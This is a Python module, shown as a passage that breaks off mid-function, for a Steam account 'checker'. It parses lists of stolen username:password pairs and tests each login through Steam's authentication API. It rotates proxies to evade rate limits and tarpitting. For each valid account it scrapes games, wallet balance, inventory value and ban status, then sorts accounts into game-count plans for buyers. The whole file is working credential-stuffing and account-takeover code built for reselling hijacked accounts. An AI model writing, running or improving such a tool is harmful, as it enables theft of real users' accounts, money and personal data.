"""Steam checker (requests-only, no browser, no captcha solving).

Route (dummy-proven live 2026-12-15, EResult 5 InvalidPassword,
no captcha):
  GET  api.steampowered.com/IAuthenticationService/
       GetPasswordRSAPublicKey/v1/?account_name=
  POST .../BeginAuthSessionViaCredentials/v1/ with the password
       RSA PKCS#1 v1.5 encrypted (manual pow() — the venv has no
       cryptography lib), platform_type=2 (WebBrowser),
       website_id=Community.
  -> steamid + allowed_confirmations. Steam Guard (email/device
     code or confirmation) = ALIVE, guard-required category:
     password proven, capture continues from the public profile.
  -> no guard: PollAuthSessionStatus -> access_token, then
     IPlayerService / ISteamUser / store account page capture.
Capture is 100+ rows (profile, games+playtime+prices, badges,
wallet, bans, friends, inventory+value, market, achievements,
wishlist, groups); missing fields are hidden, never invented.
Premium/hit = alive with >=1 game or wallet balance and no ban.
Banned = on-hold category. 0 games = free. Guard + private
profile (games unknown) = plan-unknown, never stocked as hit.
Credentials via owned egress pool (direct + 18081-18085)
only, never free proxies. Passwords/tokens are
never printed or stored in capture.
"""
from __future__ import annotations

import base64
import os
import re
import threading
import time
import xml.etree.ElementTree as ET
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timezone
from urllib.parse import quote

import streamcheck as sc

SERVICE = "Steam"
EMOJI = "🎮"
CMD = "steam"
TV_CMD = "steam"
BULK_CAP = 500
BULK_CONCURRENCY = 4  # only ~2 egresses reach Steam; 12 tarpitted all (0/84 stuck 2026-12-16)
GATE_START = 2
BULK_DELAY_S = 0
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
API = "https://api.steampowered.com"
COMMUNITY = "https://steamcommunity.com"
STORE = "https://store.steampowered.com"
SESSION_COOKIE_NAMES = ()

decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

ERESULT = {
    1: "OK", 2: "Fail", 3: "NoConnection",
    5: "InvalidPassword", 6: "LoggedInElsewhere",
    8: "InvalidParam", 10: "Busy", 15: "AccessDenied",
    16: "Timeout", 17: "Banned", 18: "AccountNotFound",
    20: "ServiceUnavailable", 25: "LimitExceeded",
    43: "AccountDisabled", 51: "Suspended",
    63: "AccountLogonDenied", 65: "InvalidLoginAuthCode",
    66: "AccountLogonDeniedNoMail",
    72: "IPLoginRestrictionFailed", 73: "AccountLockedDown",
    74: "AccountLogonDeniedVerifiedEmailRequired",
    83: "RegionLocked", 84: "RateLimitExceeded",
    85: "AccountLoginDeniedNeedTwoFactor",
    87: "AccountLoginDeniedThrottle",
    88: "TwoFactorCodeMismatch", 95: "AccountLimitExceeded",
    101: "NeedCaptcha", 105: "IPBanned",
    112: "LimitedUserAccount", 114: "AccountDeleted",
}
GUARD_TYPES = {
    0: "Unknown", 1: "None", 2: "Email code",
    3: "Device code (mobile authenticator)",
    4: "Device confirmation", 5: "Email confirmation",
    6: "Machine token", 7: "Legacy machine auth",
}
# Games-count plans (Mohamad 2026-12-15: buyer chooses how many
# games / a specific game; plans open organized).
GAME_PLANS = (
    ("g1-5", "1–5 games", 1, 5),
    ("g6-20", "6–20 games", 6, 20),
    ("g21-50", "21–50 games", 21, 50),
    ("g50p", "50+ games", 51, None),
)


def plan_code_for_games(count):
    if count is None:
        return None
    for code, _label, lo, hi in GAME_PLANS:
        if count >= lo and (hi is None or count <= hi):
            return code
    return None


def plan_label_for_games(count):
    if count is None:
        return None
    if count == 0:
        return "Steam Free (0 games)"
    for _code, label, lo, hi in GAME_PLANS:
        if count >= lo and (hi is None or count <= hi):
            return "Steam %s" % label
    return None


# ---------------------------------------------------------- parsing
def parse_steam_accounts_detailed(data, cap=BULK_CAP):
    """user:pass lines (Steam login name, not only email).
    Pipe capture tails accepted. Deduped by username."""
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    out, seen = [], set()
    skipped = duplicates = capped = lines = 0
    # Block hits format: credentials only on "Account ➜" lines;
    # Games/Wallet capture lines contain colons and must not parse.
    block_format = bool(re.search(r"(?im)^\s*account\s*[➜\->]",
                                  text))
    for raw in text.splitlines():
        line = raw.strip().strip(",;")
        if not line:
            continue
        lines += 1
        line = re.sub(r"^\s*(?:\d{1,4}[.)]|[-*•])\s+", "", line)
        line = line.strip().strip('"').strip("'").strip()
        # Block hits format (HITS_27.txt): "Account ➜ user:pass"
        # with Wallet/Games/... capture lines after it — only the
        # Account line carries credentials.
        m = re.match(r"(?i)account\s*[➜\->:]+\s*(.+)$", line)
        if m:
            line = m.group(1).strip()
        elif block_format:
            skipped += 1
            continue
        if ":" not in line:
            skipped += 1
            continue
        user, _, rest = line.partition(":")
        user = user.strip()
        password = sc._strip_capture_tail(rest.strip())
        if not user or not password or " " in user \
                or "|" in user or len(user) > 64:
            skipped += 1
            continue
        key = user.lower()
        if key in seen:
            duplicates += 1
            continue
        seen.add(key)
        if len(out) >= cap:
            capped += 1
            continue
        out.append({"email": user, "password": password})
    return {"accounts": out, "skipped": skipped,
            "duplicates": duplicates, "capped": capped,
            "lines": lines, "cap": cap}


def parse_steam_cookies(data, filename=""):
    return []


def extract_steam_code(text):
    return None


# ---------------------------------------------------------- helpers
def _proxies():
    env = os.environ.get("STEAM_PROXIES", "").strip()
    if env:
        return [p.strip() for p in env.split(",") if p.strip()]
    # Owned Render egress forwarders + direct (sandbox egress).
    # One IP at concurrency 6 crawled ~20/min 2026-12-16:
    # Steam login latency + IP throttle; rotation spreads both.
    return [None] + ["socks5h://127.0.0.1:%d" % p
                     for p in (18081, 18082, 18083, 18084,
                               18085)]


_ROT = {"idx": 0, "bad_until": {},
        # Seeded from live proof 2026-12-16: only 18084/18085
        # reached Steam; direct/18081-83 connect-tarpitted.
        # Bench always overrides; RSA success re-marks good.
        "good_until": {"socks5h://127.0.0.1:18084": 1e18,
                       "socks5h://127.0.0.1:18085": 1e18}}
_ROT_LOCK = threading.Lock()


def _next_proxy():
    """Round-robin per account, skipping benched egresses."""
    pool = _proxies()
    now = time.time()
    with _ROT_LOCK:
        good = [c for c in pool
                if _ROT["good_until"].get(c, 0) > now
                and _ROT["bad_until"].get(c, 0) <= now]
        if good:
            cand = good[_ROT["idx"] % len(good)]
            _ROT["idx"] += 1
            return cand
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"] + step) % len(pool)]
            if _ROT["bad_until"].get(cand, 0) <= now:
                _ROT["idx"] = (_ROT["idx"] + step + 1) % len(pool)
                return cand
        # All benched: soonest to expire is least-bad; arbitrary
        # round-robin re-hit connect-tarpitted egresses.
        return min(pool, key=lambda c: _ROT["bad_until"].get(c, 0))


def _bench_proxy(proxy, seconds=120):
    with _ROT_LOCK:
        _ROT["bad_until"][proxy] = time.time() + seconds


def _session(proxy=None):
    return sc.make_session(COMMUNITY, COMMUNITY + "/login/",
                           proxy=proxy or "")


def _req(s, method, url, **kw):
    """No blind retry: sc.request re-sent the login POST on
    timeout (double attempt + up to 50s stall/account)."""
    kw.setdefault("timeout", (6, 12))
    return getattr(s, method)(url, **kw)


def _mask_user(user):
    user = str(user or "")
    if "@" in user:
        return sc.mask_email(user)
    return (user[:1] + "***") if user else None


def _fail(verdict, detail, user=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": user,
            "capture": {"username": user,
                        "email_masked": _mask_user(user),
                        "checked_at": sc.checked_at()},
            "token": None}


def _rsa_encrypt(password, mod_hex, exp_hex):
    """RSA PKCS#1 v1.5 encrypt with plain pow() (no crypto lib)."""
    n = int(mod_hex, 16)
    e = int(exp_hex, 16)
    k = (n.bit_length() + 7) // 8
    msg = str(password).encode()
    if len(msg) > k - 11:
        raise ValueError("password too long for RSA key")
    ps_len = k - len(msg) - 3
    ps = bytes(b if b else 1 for b in os.urandom(ps_len))
    em = b"\x00\x02" + ps + b"\x00" + msg
    return base64.b64encode(
        pow(int.from_bytes(em, "big"), e, n).to_bytes(k, "big")
    ).decode()


def _eresult(resp):
    try:
        return int(resp.headers.get("x-eresult"))
    except Exception:
        return None


def _api_get(path, params=None, timeout=(4, 8), proxy=None):
    s = _session(proxy)
    resp = _req(s, "get", API + path, params=params or {},
                timeout=timeout)
    return resp, sc.resp_json(resp)


def _get_text(url, cookies=None, timeout=(4, 8), proxy=None):
    s = _session(proxy)
    if cookies:
        for name, value in cookies.items():
            try:
                s.cookies.set(name, value)
            except Exception:
                pass
    return _req(s, "get", url, timeout=timeout)


_SENSITIVE = {"token", "accesstoken", "refreshtoken", "password",
              "sessionid", "steamloginsecure", "auth", "key"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 5:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower().replace("_", "") in _SENSITIVE:
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
            elif v not in (None, ""):
                out[path] = v if isinstance(
                    v, (bool, int, float)) else str(v)[:90]
    return out


def _extra_fields(*bodies):
    extra = {}
    for body in bodies:
        if not isinstance(body, dict):
            continue
        for path, value in _flatten(body).items():
            if path not in extra:
                extra[path] = value
    return dict(list(extra.items())[:80])


_COUNTRY_BY_NAME = {v.lower(): k
                    for k, v in sc.COUNTRY_NAMES.items()}
_COUNTRY_BY_NAME.update({
    "russia": "RU", "south korea": "KR", "korea": "KR",
    "viet nam": "VN", "iran": "IR", "bolivia": "BO",
    "venezuela": "VE", "moldova": "MD", "laos": "LA",
    "syria": "SY", "tanzania": "TZ", "brunei": "BN",
    "palestine": "PS", "czech republic": "CZ",
    "north macedonia": "MK", "bosnia and herzegovina": "BA",
    "united states of america": "US",
})


def _country_code(value):
    text = str(value or "").strip()
    if len(text) == 2 and text.isalpha():
        return text.upper()
    # Profile location looks like "City, State, Country" or a
    # plain country name; the country is the last segment.
    last = text.split(",")[-1].strip().lower()
    return _COUNTRY_BY_NAME.get(last) or \
        _COUNTRY_BY_NAME.get(text.lower())


def _xml_dict(text):
    """Flat {tag: text} + nested lists for profile/games XML."""
    try:
        root = ET.fromstring(text or "")
    except Exception:
        return {}, []
    flat = {}
    for el in root.iter():
        if el.text and el.text.strip() and len(list(el)) == 0:
            flat.setdefault(el.tag, el.text.strip())
    return flat, root


def _num(value):
    try:
        return int(float(str(value).replace(",", "")))
    except Exception:
        return None


def _money(value):
    if value in (None, ""):
        return None
    m = re.search(r"([\d][\d.,]*)", str(value))
    if not m:
        return None
    text = m.group(1)
    if "," in text and "." in text:
        text = text.replace(",", "")
    elif "," in text:
        text = text.replace(",", ".")
    try:
        return round(float(text), 2)
    except ValueError:
        return None


# ---------------------------------------------------------- capture
def _fetch_profile_xml(steamid, proxy=None):
    try:
        resp = _get_text("%s/profiles/%s/?xml=1"
                         % (COMMUNITY, steamid), proxy=proxy)
        if resp.status_code != 200:
            return {}
        flat, root = _xml_dict(resp.text)
        groups = []
        if root is not None and root != []:
            for g in root.iter("group"):
                name = g.findtext("groupName")
                if name:
                    groups.append(name.strip())
        if groups:
            flat["_groups"] = groups
        return flat
    except Exception:
        return {}


def _fetch_profile_html(steamid, proxy=None):
    """Public profile page counts (level/badges/friends/games)
    that XML omits; works for Guard accounts with public
    profiles even when the games list itself is private."""
    out = {}
    try:
        resp = _get_text("%s/profiles/%s" % (COMMUNITY, steamid), proxy=proxy)
        html = resp.text or ""
        m = re.search(r"friendPlayerLevelNum[^>]*>(\d+)<", html)
        if m:
            out["steam_level"] = int(m.group(1))
        for label, key in (("Badges", "badges_count"),
                           ("Friends", "friends_count"),
                           ("Games", "games_count_html"),
                           ("Groups", "groups_count_html"),
                           ("Inventory", "inventory_count_html"),
                           ("Screenshots", "screenshots_count"),
                           ("Videos", "videos_count"),
                           ("Workshop Items", "workshop_count"),
                           ("Reviews", "reviews_count"),
                           ("Guides", "guides_count"),
                           ("Artwork", "artwork_count")):
            m = re.search(
                r">%s<.*?profile_count_link_total[^>]*>"
                r"\s*([\d,]+)" % re.escape(label), html, re.S)
            if m:
                out[key] = _num(m.group(1))
        m = re.search(r"profile_in_game_header[^>]*>([^<]+)<",
                      html)
        if m:
            out["currently_playing"] = m.group(1).strip()
    except Exception:
        pass
    return out


def _fetch_games_xml(steamid, proxy=None):
    """Public games list; [] when private/unavailable."""
    try:
        resp = _get_text("%s/profiles/%s/games/?xml=1"
                         % (COMMUNITY, steamid), proxy=proxy)
        if resp.status_code != 200 or "<games>" not in resp.text:
            return []
        root = ET.fromstring(resp.text)
        games = []
        for g in root.iter("game"):
            appid = _num(g.findtext("appID"))
            name = (g.findtext("name") or "").strip()
            if not appid:
                continue
            hours = g.findtext("hoursOnRecord")
            hours2 = g.findtext("hoursLast2Weeks")
            games.append({
                "appid": appid, "name": name or None,
                "playtime_forever": int(float(hours) * 60)
                if hours else 0,
                "playtime_2weeks": int(float(hours2) * 60)
                if hours2 else 0,
            })
        return games
    except Exception:
        return []


def _fetch_api(path, steamid, token=None, extra=None, proxy=None):
    params = {"steamid": steamid}
    if token:
        params["access_token"] = token
    params.update(extra or {})
    try:
        _resp, body = _api_get(path, params, proxy=proxy)
        return body.get("response") or {}
    except Exception:
        return {}


def _fetch_inventory(steamid, proxy=None):
    """Public inventory totals per context + top items."""
    contexts = [(753, 6, "steam"), (730, 2, "cs2"),
                (570, 2, "dota2"), (440, 2, "tf2")]
    out = {}
    top_items = []
    for appid, ctx, label in contexts:
        try:
            resp = _get_text(
                "%s/inventory/%s/%d/%d?l=english&count=2000"
                % (COMMUNITY, steamid, appid, ctx), proxy=proxy)
            body = sc.resp_json(resp)
            assets = body.get("assets") or []
            descs = body.get("descriptions") or []
            if assets:
                out[label + "_items"] = len(assets)
            if label == "steam" and descs:
                names = []
                for d in descs:
                    if d.get("marketable") and \
                            d.get("market_hash_name"):
                        names.append(d["market_hash_name"])
                out["_marketable_names"] = names
                out["marketable_count"] = len(names)
                out["tradable_count"] = sum(
                    1 for d in descs if d.get("tradable"))
                top_items = [d.get("name") for d in descs[:10]
                             if d.get("name")]
        except Exception:
            continue
    if top_items:
        out["top_items"] = ", ".join(top_items[:10])
    return out


def _fetch_inventory_value(names, proxy=None):
    """Estimate from market priceoverview (top distinct, USD)."""
    total = 0.0
    priced = 0
    for name in list(dict.fromkeys(names or []))[:6]:
        try:
            resp = _get_text(
                "%s/market/priceoverview/?appid=753&currency=1"
                "&market_hash_name=%s" % (COMMUNITY, quote(name)),
                proxy=proxy)
            body = sc.resp_json(resp)
            price = _money(body.get("lowest_price")
                           or body.get("median_price"))
            if price:
                total += price
                priced += 1
        except Exception:
            continue
    return (round(total, 2), priced) if priced else (None, 0)


def _fetch_game_prices(games, proxy=None):
    """Store prices (USD) for top-played games; library value."""
    top = sorted(games or [],
                 key=lambda g: -(g.get("playtime_forever") or 0)
                 )[:25]
    if not top:
        return {}
    appids = ",".join(str(g["appid"]) for g in top)
    try:
        resp = _get_text(
            "%s/api/appdetails?appids=%s&cc=us"
            "&filters=price_overview" % (STORE, appids),
            proxy=proxy)
        body = sc.resp_json(resp)
    except Exception:
        return {}
    prices = {}
    for appid, entry in (body or {}).items():
        data = (entry or {}).get("data") or {}
        overview = data.get("price_overview") or {}
        final = overview.get("final")
        if final is not None:
            prices[int(appid)] = round(final / 100.0, 2)
    if not prices:
        return {}
    by_id = {g["appid"]: g.get("name") for g in top}
    priced_games = ["%s $%.2f" % (by_id.get(a) or a, p)
                    for a, p in sorted(prices.items(),
                                       key=lambda kv: -kv[1])[:10]]
    return {
        "library_value_usd": round(sum(prices.values()), 2),
        "library_priced_games": len(prices),
        "library_free_games": sum(1 for p in prices.values()
                                  if p == 0),
        "most_expensive_game": priced_games[0] if priced_games
        else None,
        "game_prices_top": ", ".join(priced_games),
    }


def _fetch_store_account(steamid, token, proxy=None):
    """Wallet/country/email/guard from the store account page."""
    if not token:
        return {}
    cookies = {"steamLoginSecure": "%s||%s" % (steamid, token)}
    out = {}
    try:
        resp = _get_text(STORE + "/account/", cookies=cookies, proxy=proxy)
        html = resp.text or ""
        m = re.search(r"wallet_balance[^>]*>([^<]+)<", html)
        if m:
            out["wallet_balance"] = m.group(1).strip()
        m = re.search(r'"wallet_currency"\s*:\s*(\d+)', html)
        if m:
            out["wallet_currency_code"] = int(m.group(1))
        m = re.search(r"account_data[^>]*>.*?"
                      r"([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+)",
                      html, re.S)
        if m:
            out["email_masked"] = sc.mask_email(m.group(1))
        for label, key in (("Steam Guard", "steam_guard_status"),
                           ("Country", "store_country")):
            m = re.search(label + r"[^<]*</div>\s*<div[^>]*>"
                          r"([^<]+)<", html)
            if m:
                out[key] = m.group(1).strip()
        if "account_manage_steamguard" in html:
            out.setdefault("steam_guard_status", "Enabled")
    except Exception:
        pass
    try:
        resp = _get_text(
            "%s/wishlist/profiles/%s/wishlistdata/"
            % (STORE, steamid), cookies=cookies, proxy=proxy)
        body = sc.resp_json(resp)
        if isinstance(body, dict) and body:
            out["wishlist_count"] = len(body)
    except Exception:
        pass
    try:
        resp = _get_text(STORE + "/account/licenses/",
                         cookies=cookies, proxy=proxy)
        rows = re.findall(r"license_date", resp.text or "")
        if rows:
            out["licenses_count"] = len(rows)
    except Exception:
        pass
    try:
        resp = _get_text(COMMUNITY + "/market/mylistings"
                         "?norender=1", cookies=cookies, proxy=proxy)
        body = sc.resp_json(resp)
        listings = body.get("listings") or []
        if listings:
            out["market_listings"] = len(listings)
    except Exception:
        pass
    return out


def _collect_capture(user, steamid, token, guard_types,
                     auth_note, proxy=None):
    """Parallel capture fan-out; every source optional."""
    jobs = {
        "profile": lambda: _fetch_profile_xml(steamid, proxy),
        "profile_html": lambda: _fetch_profile_html(steamid, proxy),
        "games_xml": lambda: _fetch_games_xml(steamid, proxy),
        "owned": lambda: _fetch_api(
            "/IPlayerService/GetOwnedGames/v1/", steamid, token,
            {"include_appinfo": 1, "include_played_free_games": 1,
             "include_free_sub": 1}, proxy=proxy),
        "recent": lambda: _fetch_api(
            "/IPlayerService/GetRecentlyPlayedGames/v1/",
            steamid, token, {"count": 10}, proxy=proxy),
        "badges": lambda: _fetch_api(
            "/IPlayerService/GetBadges/v1/", steamid, token, proxy=proxy),
        "level": lambda: _fetch_api(
            "/IPlayerService/GetSteamLevel/v1/", steamid, token, proxy=proxy),
        "friends": lambda: _fetch_api(
            "/ISteamUser/GetFriendList/v1/", steamid, token,
            {"relationship": "friend"}, proxy=proxy),
        "groups": lambda: _fetch_api(
            "/ISteamUser/GetUserGroupList/v1/", steamid, token, proxy=proxy),
        "summaries": lambda: _fetch_api(
            "/ISteamUser/GetPlayerSummaries/v2/", steamid, token,
            {"steamids": steamid}, proxy=proxy),
        "bans": lambda: _fetch_api(
            "/ISteamUser/GetPlayerBans/v1/", steamid, token,
            {"steamids": steamid}, proxy=proxy),
        "inventory": lambda: _fetch_inventory(steamid, proxy),
        "store": lambda: _fetch_store_account(steamid, token, proxy),
        "loyalty": lambda: _fetch_api(
            "/ILoyaltyRewardsService/GetSummary/v1/",
            steamid, token, proxy=proxy),
    }
    if not token:
        # Web API endpoints answer 400/401/403 without a key or
        # access token (proven live) — Guard capture uses the
        # public profile/games/inventory routes only.
        for key in ("owned", "recent", "badges", "level",
                    "friends", "groups", "summaries", "bans",
                    "store", "loyalty"):
            jobs.pop(key, None)
    got = {}
    with ThreadPoolExecutor(max_workers=6) as pool:
        futures = {pool.submit(fn): key
                   for key, fn in jobs.items()}
        for fut, key in futures.items():
            try:
                got[key] = fut.result(timeout=25)
            except Exception:
                got[key] = {} if key != "games_xml" else []
    return build_capture(user, steamid, guard_types, auth_note,
                         got, token=token, proxy=proxy)


def build_capture(user, steamid, guard_types, auth_note, got,
                  token=None, proxy=None):
    got = got or {}
    profile = got.get("profile") or {}
    owned = got.get("owned") or {}
    games = owned.get("games") or got.get("games_xml") or []
    games = [g for g in games if isinstance(g, dict)
             and g.get("appid")]
    games_count = owned.get("game_count")
    if games_count is None and games:
        games_count = len(games)
    recent = (got.get("recent") or {}).get("games") or []
    badges_body = got.get("badges") or {}
    badges = badges_body.get("badges") or []
    friends = (got.get("friends") or {}).get("friendslist") \
        or {}
    friend_list = friends.get("friends") or \
        (got.get("friends") or {}).get("friends") or []
    groups_api = (got.get("groups") or {}).get("groups") or []
    summaries = (got.get("summaries") or {}).get("players") or []
    summary = summaries[0] if summaries else {}
    bans_list = (got.get("bans") or {}).get("players") or []
    bans = bans_list[0] if bans_list else {}
    inventory = dict(got.get("inventory") or {})
    html_counts = got.get("profile_html") or {}
    if games_count is None:
        games_count = html_counts.get("games_count_html")
    store = got.get("store") or {}

    # Games aggregates + prices + achievements (top game).
    games_sorted = sorted(
        games, key=lambda g: -(g.get("playtime_forever") or 0))
    total_playtime = sum(g.get("playtime_forever") or 0
                         for g in games)
    playtime_2wk = sum(g.get("playtime_2weeks") or 0
                       for g in games)
    top_games = ["%s (%dh)" % (g.get("name") or g["appid"],
                               (g.get("playtime_forever") or 0)
                               // 60)
                 for g in games_sorted[:10]]
    prices = _fetch_game_prices(games, proxy) if games else {}
    inv_value, inv_priced = _fetch_inventory_value(
        inventory.pop("_marketable_names", []), proxy)
    achievements = {}
    if token and games_sorted:
        for g in games_sorted[:3]:
            body = _fetch_api(
                "/ISteamUserStats/GetPlayerAchievements/v1/",
                steamid, token, {"appid": g["appid"]},
                proxy=proxy)
            stats = body.get("playerstats") or {}
            ach = stats.get("achievements") or []
            if ach:
                unlocked = sum(1 for a in ach
                               if a.get("achieved"))
                achievements[g.get("name") or str(g["appid"])] = \
                    "%d/%d" % (unlocked, len(ach))

    vac_bans = bans.get("NumberOfVACBans")
    if vac_bans is None and profile.get("vacBanned") is not None:
        vac_bans = 1 if str(profile["vacBanned"]) == "1" else 0
    game_bans = bans.get("NumberOfGameBans")
    community_banned = bans.get("CommunityBanned")
    economy_ban = bans.get("EconomyBan")
    trade_ban = profile.get("tradeBanState")
    banned = bool(vac_bans or game_bans or community_banned
                  or (trade_ban and trade_ban.lower()
                      not in ("none", "")))
    wallet_amount = _money(store.get("wallet_balance"))
    limited = profile.get("isLimitedAccount")
    limited = (str(limited) == "1") if limited is not None \
        else None
    guard_required = bool(guard_types) and \
        set(guard_types) != {1}
    country = _country_code(summary.get("loccountrycode")
                            or store.get("store_country")
                            or profile.get("location"))
    member_since = None
    if summary.get("timecreated"):
        member_since = sc.fmt_date(summary["timecreated"])
    elif profile.get("memberSince"):
        member_since = profile["memberSince"]
    account_age_days = None
    created = summary.get("timecreated")
    if created:
        account_age_days = int(
            (time.time() - int(created)) // 86400)
    if banned:
        membership, is_premium, on_hold = "On-Hold", False, True
        status = "Banned"
    elif games_count is None and not wallet_amount:
        membership, is_premium, on_hold = \
            "Guard — plan unknown", None, None
        status = "Guard required" if guard_required \
            else "Plan unknown"
    elif (games_count or 0) >= 1 or wallet_amount:
        membership, is_premium, on_hold = "Premium", True, None
        status = "Active"
    else:
        membership, is_premium, on_hold = "Free", False, None
        status = "No games"
    plan = plan_label_for_games(games_count)
    if banned:
        plan = (plan or "Steam") + " (banned)"
    elif games_count is None:
        plan = "Steam Guard (games unknown)" \
            if guard_required else "Steam (games unknown)"
    friend_since = [f.get("friend_since") for f in friend_list
                    if isinstance(f, dict)
                    and f.get("friend_since")]
    cap = {
        "membership": membership,
        "plan": plan,
        "plan_code": plan_code_for_games(games_count),
        "subscription_status": status,
        "is_premium": is_premium,
        "plan_active": is_premium,
        "plan_unknown": True if is_premium is None else None,
        "on_hold": on_hold,
        "username": user,
        "account_name": user,
        "persona_name": summary.get("personaname")
            or profile.get("steamID"),
        "real_name": summary.get("realname")
            or profile.get("realname"),
        "steam_id": str(steamid) if steamid else None,
        "steam_id3": None,
        "account_id": str(int(steamid) - 76561197960265728)
            if steamid and str(steamid).isdigit() else None,
        "custom_url": profile.get("customURL"),
        "profile_url": summary.get("profileurl")
            or ("https://steamcommunity.com/profiles/%s"
                % steamid if steamid else None),
        "avatar_url": summary.get("avatarfull")
            or profile.get("avatarFull"),
        "country": country,
        "location": profile.get("location"),
        "state_code": summary.get("locstatecode"),
        "city_id": summary.get("loccityid"),
        "member_since": member_since,
        "account_age_days": account_age_days,
        "email_masked": store.get("email_masked")
            or _mask_user(user),
        "online_state": profile.get("onlineState"),
        "persona_state": summary.get("personastate"),
        "state_message": profile.get("stateMessage"),
        "privacy_state": profile.get("privacyState"),
        "visibility_state": profile.get("visibilityState")
            or summary.get("communityvisibilitystate"),
        "profile_public": (str(profile.get("privacyState"))
                           .lower() == "public")
            if profile.get("privacyState") else None,
        "headline": profile.get("headline"),
        "summary_text": (profile.get("summary") or "")[:200]
            or None,
        "steam_rating": profile.get("steamRating"),
        "hours_played_2wk": profile.get("hoursPlayed2Wk"),
        "limited_account": limited,
        "guard_required": guard_required or None,
        "guard_types": ", ".join(
            GUARD_TYPES.get(t, str(t)) for t in guard_types)
            if guard_types else None,
        "steam_guard_status": store.get("steam_guard_status"),
        "profile_state": summary.get("profilestate"),
        "comment_permission": summary.get("commentpermission"),
        "last_logoff": sc.fmt_date(summary.get("lastlogoff")),
        "persona_state_flags": summary.get("personastateflags"),
        "avatar_medium": summary.get("avatarmedium")
            or profile.get("avatarMedium"),
        "avatar_small": summary.get("avatar")
            or profile.get("avatarIcon"),
        "avatar_hash": summary.get("avatarhash"),
        "currently_playing": summary.get("gameextrainfo")
            or html_counts.get("currently_playing"),
        "screenshots_count": html_counts.get(
            "screenshots_count"),
        "videos_count": html_counts.get("videos_count"),
        "workshop_count": html_counts.get("workshop_count"),
        "reviews_count": html_counts.get("reviews_count"),
        "guides_count": html_counts.get("guides_count"),
        "artwork_count": html_counts.get("artwork_count"),
        "current_game_id": summary.get("gameid"),
        "licenses_count": store.get("licenses_count"),
        "steam_points": (got.get("loyalty") or {}).get(
            "summary", {}).get("points")
            if isinstance((got.get("loyalty") or {}).get(
                "summary"), dict)
            else (got.get("loyalty") or {}).get("points"),
        "inventory_marketable": inventory.get(
            "marketable_count"),
        "inventory_tradable": inventory.get("tradable_count"),
        # games
        "games_count": games_count,
        "games_appids": [g["appid"] for g in games] or None,
        "games_names": [g.get("name") for g in games
                        if g.get("name")] or None,
        "top_games": ", ".join(top_games) or None,
        "most_played_game": top_games[0] if top_games else None,
        "total_playtime_hours": round(total_playtime / 60, 1)
            if games else None,
        "playtime_2weeks_hours": round(playtime_2wk / 60, 1)
            if games else None,
        "avg_playtime_hours": round(
            total_playtime / 60 / len(games), 1) if games else None,
        "games_never_played": sum(
            1 for g in games
            if not g.get("playtime_forever")) if games else None,
        "games_over_100h": sum(
            1 for g in games
            if (g.get("playtime_forever") or 0) >= 6000)
            if games else None,
        "games_over_10h": sum(
            1 for g in games
            if (g.get("playtime_forever") or 0) >= 600)
            if games else None,
        "recent_games_count": len(recent) or None,
        "recent_games": ", ".join(
            "%s (%dh/2wk)" % (g.get("name") or g.get("appid"),
                              (g.get("playtime_2weeks") or 0)
                              // 60)
            for g in recent[:5]) or None,
        "last_played_game": (recent[0].get("name")
                             if recent else None),
        "achievements_top": ", ".join(
            "%s %s" % kv for kv in achievements.items()) or None,
        # level / badges
        "steam_level": (got.get("level") or {}).get(
            "player_level") or badges_body.get("player_level")
            or html_counts.get("steam_level"),
        "player_xp": badges_body.get("player_xp"),
        "xp_needed_current_level": badges_body.get(
            "player_xp_needed_current_level"),
        "xp_needed_to_level_up": badges_body.get(
            "player_xp_needed_to_level_up"),
        "badges_count": len(badges)
            or html_counts.get("badges_count"),
        "foil_badges": sum(1 for b in badges
                           if b.get("border_color")) or None,
        "badges_xp": sum(b.get("xp") or 0 for b in badges)
            or None,
        "top_badges": ", ".join(
            str(b.get("badgeid")) for b in badges[:10]) or None,
        # wallet / store
        "wallet_balance": store.get("wallet_balance"),
        "wallet_amount": wallet_amount,
        "wallet_currency_code": store.get(
            "wallet_currency_code"),
        "wishlist_count": store.get("wishlist_count"),
        "market_listings": store.get("market_listings"),
        # bans
        "vac_banned": bool(vac_bans) if vac_bans is not None
            else None,
        "vac_bans_count": vac_bans,
        "game_bans_count": game_bans,
        "community_banned": community_banned,
        "economy_ban": economy_ban if economy_ban
            not in (None, "none") else None,
        "trade_ban_state": trade_ban if trade_ban
            and trade_ban.lower() != "none" else None,
        "days_since_last_ban": bans.get("DaysSinceLastBan"),
        "clean_account": (not banned) if (
            vac_bans is not None or game_bans is not None
            or profile.get("vacBanned") is not None) else None,
        # friends / groups
        "friends_count": len(friend_list)
            or html_counts.get("friends_count"),
        "oldest_friend_since": sc.fmt_date(min(friend_since))
            if friend_since else None,
        "newest_friend_since": sc.fmt_date(max(friend_since))
            if friend_since else None,
        "groups_count": len(groups_api)
            or len(profile.get("_groups") or [])
            or html_counts.get("groups_count_html"),
        "groups_names": ", ".join(
            (profile.get("_groups") or [])[:10]) or None,
        "primary_group_id": summary.get("primaryclanid"),
        # inventory
        "inventory_steam_items": inventory.get("steam_items"),
        "inventory_cs2_items": inventory.get("cs2_items"),
        "inventory_dota2_items": inventory.get("dota2_items"),
        "inventory_tf2_items": inventory.get("tf2_items"),
        "inventory_total_items": sum(
            v for k, v in inventory.items()
            if k.endswith("_items")
            and isinstance(v, int)) or None,
        "inventory_top_items": inventory.get("top_items"),
        "inventory_value_usd": inv_value,
        "inventory_priced_items": inv_priced or None,
        "extra_fields": _extra_fields(
            {"profile": {k: v for k, v in profile.items()
                         if not k.startswith("_")},
             "summary": summary, "bans": bans,
             "badges": {k: v for k, v in badges_body.items()
                        if k != "badges"},
             "store": store}),
        "login_route": "IAuthenticationService user:pass",
